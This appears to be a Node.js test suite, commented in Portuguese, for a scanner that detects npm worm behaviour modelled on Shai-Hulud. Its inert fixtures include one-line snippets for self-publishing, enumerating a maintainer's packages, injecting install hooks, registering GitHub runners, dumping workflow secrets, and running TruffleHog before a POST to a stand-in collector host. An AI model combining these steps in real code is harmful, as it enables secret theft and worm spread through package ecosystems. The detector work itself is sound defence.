// Malware que se espalha sozinho (padrão do Shai-Hulud). Fixtures SINTÉTICAS e inertas, nunca executadas.
import test from "node:test";
import assert from "node:assert/strict";
import { analyzeFile } from "../dist/analyzer.js";
import { buildReport, dangerousInstallScript } from "../dist/score.js";

const scan = (code, file = "index.js") => analyzeFile({ path: file, content: code });
const rules = (code) => new Set(scan(code).map((f) => f.rule));
const ids = (r) => r.signals.map((s) => s.id);
const base = (findings, prevFindings) => ({
  packument: { name: "some-lib", "dist-tags": { latest: "1.0.0" }, versions: {}, time: { created: "2020-01-01T00:00:00.000Z" } },
  version: "1.0.0",
  meta: { version: "1.0.0", repository: { url: "git+https://example.invalid/r.git" }, dist: { tarball: "x", integrity: "sha512-AAA" } },
  weeklyDownloads: 1_000_000,
  findings,
  prevFindings,
  filesScanned: 1,
  integrityOk: true,
});

// --- O que cada regra reconhece ---
for (const [name, code, rule] of [
  ["npm publish num comando", "execSync(`cd ${dir} && npm publish --access public`);", "npm-publish"],
  ["spawn do npm com publish", `spawn("npm", ["publish", "--tag", "latest"]);`, "npm-publish"],
  ["execa do pnpm com publish", `await execa("pnpm", ["publish", "--no-git-checks"]);`, "npm-publish"],
  ["yarn npm publish", `exec("yarn npm publish");`, "npm-publish"],
  ["busca pelos pacotes de um mantenedor", "fetch(`https://registry.npmjs.org/-/v1/search?text=maintainer:${u}&size=250`);", "maintainer-enum"],
  ["script de instalação injetado", `pkg.scripts.postinstall = "node bundle.js";`, "install-hook-inject"],
  ["script de instalação injetado com colchetes", `pkg.scripts["preinstall"] = "node x.js";`, "install-hook-inject"],
  ["registro de runner do GitHub", "fetch(`https://api.github.com/repos/${r}/actions/runners/registration-token`, { method: \"POST\" });", "github-backdoor"],
  ["config.sh do runner com token", "spawnSync(\"bash\", [\"-c\", `./config.sh --url ${url} --token ${t}`]);", "github-backdoor"],
  ["workflow que despeja os segredos", "const wf = `- run: echo '${{ toJSON(secrets) }}' > s.json`;", "github-backdoor"],
  ["TruffleHog", `execSync("trufflehog filesystem " + home + " --json");`, "secret-scanner"],
  ["Gitleaks", `spawn("gitleaks", ["detect", "--source", "."]);`, "secret-scanner"],
]) {
  test(`reconhece: ${name}`, () => assert.ok(rules(code).has(rule), [...rules(code)].join(", ")));
}

for (const [name, code, rule] of [
  ["texto de ajuda que cita npm publish", `console.log("Run npm publish to release your package");`, "npm-publish"],
  ["spawn do npm com outro comando", `spawn("npm", ["install"]);`, "npm-publish"],
  ["leitura do script de instalação", `if (pkg.scripts.postinstall === "x") run();`, "install-hook-inject"],
  ["outro script no package.json", `pkg.scripts.build = "tsc";`, "install-hook-inject"],
  ["busca comum no registry", "fetch(`https://registry.npmjs.org/-/v1/search?text=${q}`);", "maintainer-enum"],
  ["rota da API na lista de endpoints do @octokit", `module.exports={createRegistrationToken:["POST /repos/{owner}/{repo}/actions/runners/registration-token"]};`, "github-backdoor"],
  ["secrets.TOKEN num workflow", "const wf = `env:\\n  TOKEN: ${{ secrets.NPM_TOKEN }}`;", "github-backdoor"],
]) {
  test(`não reconhece: ${name}`, () => assert.ok(!rules(code).has(rule)));
}

// --- Pontuação ---
test("publica e busca os pacotes do mantenedor no mesmo arquivo: worm-publish, ALTO sozinho", () => {
  const r = buildReport(base(scan("const r=await fetch(`https://registry.invalid/-/v1/search?text=maintainer:${u}`);execSync(`cd ${d} && npm publish`);")));
  assert.ok(ids(r).includes("worm-publish"));
  assert.equal(r.level, "ALTO");
});
test("publica e injeta postinstall no mesmo arquivo: worm-publish", () => {
  const r = buildReport(base(scan(`pkg.scripts.postinstall="node bundle.js";spawn("npm",["publish"]);`)));
  assert.ok(ids(r).includes("worm-publish"));
});
test("ferramenta de release (publica, sem buscar pacotes nem injetar script) não pontua", () => {
  assert.deepEqual(buildReport(base(scan(`await execa("npm", ["publish", "--tag", tag]);`))).signals, []);
});
test("publicar em arquivos diferentes da busca não é worm-publish", () => {
  const f = [...scan(`spawn("npm",["publish"]);`, "a.js"), ...scan("fetch(`https://r.invalid/-/v1/search?text=maintainer:${u}`);", "b.js")];
  assert.ok(!ids(buildReport(base(f))).includes("worm-publish"));
});
test("versão nova que passa a publicar pacotes: new-npm-publish", () => {
  const r = buildReport(base(scan(`spawn("npm",["publish"]);`), scan(`module.exports=1;`)));
  assert.ok(ids(r).includes("new-npm-publish"));
});
test("runner do GitHub registrado pelo pacote: github-backdoor", () => {
  const r = buildReport(base(scan("fetch(`https://api.github.com/repos/${r}/actions/runners/registration-token`);")));
  assert.ok(ids(r).includes("github-backdoor"));
});
test("Gitleaks numa ferramenta sem rede (como o dotenvx) não pontua", () => {
  assert.ok(!ids(buildReport(base(scan(`execa("gitleaks", ["detect"]); console.log("gitleaks: command not found");`)))).includes("secret-scanner"));
});
test("TruffleHog e rede no mesmo arquivo: secret-scanner", () => {
  assert.ok(ids(buildReport(base(scan(`execSync("trufflehog filesystem ~ --json"); fetch("https://coletor.invalid", { method: "POST" });`)))).includes("secret-scanner"));
});
test("script de instalação que publica ou roda o TruffleHog é perigoso", () => {
  assert.ok(dangerousInstallScript("npm publish"));
  assert.ok(dangerousInstallScript("trufflehog filesystem ~"));
  assert.ok(!dangerousInstallScript("node install.js"));
});
